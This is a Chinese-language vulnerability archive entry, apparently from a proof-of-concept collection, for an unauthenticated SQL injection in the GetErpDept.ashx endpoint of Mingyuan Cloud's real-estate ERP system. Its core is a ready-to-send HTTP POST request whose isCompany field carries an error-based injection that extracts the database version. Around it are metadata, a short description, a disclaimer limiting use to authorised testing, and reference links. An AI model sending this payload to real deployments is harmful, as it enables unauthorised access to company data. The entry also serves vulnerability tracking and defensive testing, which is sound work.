---
title: 明源云ERP系统 GetErpDept.ashx 接口存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 明源云
product: 明源云ERP系统
published: '2025-08-22'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-9984.html
biupoc_url: https://poc.biu.life/ti/C86x3jwraDUA7w8wT1W38HOb00_ytqYfnuCQbNYuG745h9qkfgg_suJh_lRGsUap_Ys54F8iU_3xfvvfg_uPC88rvrB-ZqWfWolt4NQtkcQ1V6AZvVRscqU
references:
- https://ddpoc.com/DVB-2025-9984.html
- https://cn-sec.com/archives/5119295.html
- https://www.gm7.org/archives/57666
- https://www.gm7.org/archives/86943
- https://stack.chaitin.com/poc/detail/3472
- https://www.wlaqsys.com/archives/12410
- https://cn-sec.com/archives/4429769.html
---

# 明源云ERP系统 GetErpDept.ashx 接口存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/C86x3jwraDUA7w8wT1W38HOb00_ytqYfnuCQbNYuG745h9qkfgg_suJh_lRGsUap_Ys54F8iU_3xfvvfg_uPC88rvrB-ZqWfWolt4NQtkcQ1V6AZvVRscqU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：明源云ERP系统
- **收录日期**：2025-08-22
- **PoC 状态**：Public

## 描述

明源云ERP系统是明源云集团控股有限公司开发的一款面向房地产行业的企业资源计划（ERP）解决方案，旨在帮助房地产企业实现业务数字化和精细化管理。未经身份验证的攻击者可在 GetErpDept.ashx 接口处构造恶意请求获取敏感信息内容。

## PoC

```http
POST /XmjdUI/Handle/GetErpDept.ashx HTTP/1.1
Content-Type: application/x-www-form-urlencoded

isCompany=') and 1=@@VERSION--
```

独立文件：[`pocs/2025/2025_明源云erp系统-geterpdept-ashx-接口存在sql注入漏洞.http`](../../pocs/2025/2025_明源云erp系统-geterpdept-ashx-接口存在sql注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-9984.html
- https://ddpoc.com/DVB-2025-9984.html
- https://cn-sec.com/archives/5119295.html
- https://www.gm7.org/archives/57666
- https://www.gm7.org/archives/86943
- https://stack.chaitin.com/poc/detail/3472
- https://www.wlaqsys.com/archives/12410
- https://cn-sec.com/archives/4429769.html
